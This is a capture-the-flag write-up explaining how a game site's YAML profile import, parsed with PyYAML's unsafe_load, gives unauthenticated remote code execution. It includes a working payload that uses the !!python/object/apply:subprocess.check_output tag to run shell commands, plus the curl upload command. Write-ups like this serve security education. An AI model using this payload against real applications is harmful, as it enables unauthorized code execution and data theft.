---
title: "Packable"
summary: "A controller profile .yml import is parsed with yaml.unsafe_load: the !!python/object/apply tag gives unauthenticated RCE, with the output reflected into the name field."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> **PAC-JACK** is a browser remake of the maze arcade classic. The cabinet lets you **import a controller profile** so your key bindings travel with you from machine to machine.

Importing a profile that is deserialized server-side: a lead towards **insecure deserialization**.

## Recon

Three pages: `/` (showcase), `/import` (upload a `.yml` profile, field `profile`), `/replays/` (a public folder where imported profiles are saved).

The decisive hint shows up in the `.txt` file regenerated after a benign upload:

```
buttons: {'up': 'KeyW', 'down': 'KeyS', 'chomp': 'Space'}
```

The **single quotes** are the `repr()` of a Python `dict`: the backend is **Python**, parsing **YAML**.

## Exploitation

The import handler does, in essence:

```python
import yaml
data = yaml.unsafe_load(uploaded_file)   # classic PyYAML sink
...
name = data["name"]                       # reflected in the HTML response
```

`yaml.unsafe_load()` allows `!!python/object/...` tags. `!!python/object/apply:<callable> [args]` **calls** the function at deserialization time. Since `name` is echoed back in the "PROFILE LOADED" page, we put the command output there.

Payload `exploit.yml`:

```yaml
name: !!python/object/apply:subprocess.check_output [["sh","-c","id; ls -la /; cat /flag* 2>/dev/null"]]
scheme: 8-way
buttons: {}
```

Sending it:

```bash
curl -sk -F 'profile=@exploit.yml;type=application/x-yaml' \
  https://<host>/import
```

Response (the reflected `name` field):

```
Rebuilt controller profile  b'uid=1100(packable) gid=1100(packable) groups=1100(packable)
...
WEBVERSE{REDACTED}
'
```

> The output is also saved to `/replays/<slug>-<ts>.txt`, readable over HTTP: an alternative exfiltration vector if the reflection in `name` were filtered.

## Recap

**Chain:** upload a `.yml` profile to `/import` → `yaml.unsafe_load()` (PyYAML) → `!!python/object/apply:subprocess.check_output` tag → **unauthenticated RCE** (user `packable`) → output reflected into `name` (or read from `/replays/*.txt`) → flag.
